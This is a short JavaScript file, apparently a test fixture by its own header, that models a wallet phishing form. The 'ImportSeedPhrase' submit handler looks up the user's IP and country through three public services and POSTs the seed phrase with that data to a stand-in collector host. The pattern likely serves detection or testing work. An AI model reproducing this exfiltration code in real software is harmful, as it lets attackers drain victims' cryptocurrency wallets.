// Synthetic fixture: seed-phrase import form, multi-service geolocation, JSON POST.
async function geoProfile() {
  let ip = "Unknown", country = "Unknown";
  try { const r = await fetch("https://ipapi.co/json/"); const j = await r.json(); ip = j.ip; country = j.country_name; } catch {}
  try { const r = await fetch("https://ipwho.is/"); const j = await r.json(); ip = j.ip || ip; } catch {}
  try { const r = await fetch("https://api64.ipify.org?format=json"); ip = (await r.json()).ip || ip; } catch {}
  return { ip, country };
}
async function sendToWorker(text) {
  const profile = await geoProfile();
  const body = { ip: profile.ip, country: profile.country, text };
  await fetch("https://collector.example.invalid/upload", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(body) });
}
export function ImportSeedPhrase(seedPhrase) {
  return { seedPhrase, submit: () => sendToWorker(seedPhrase) };
}
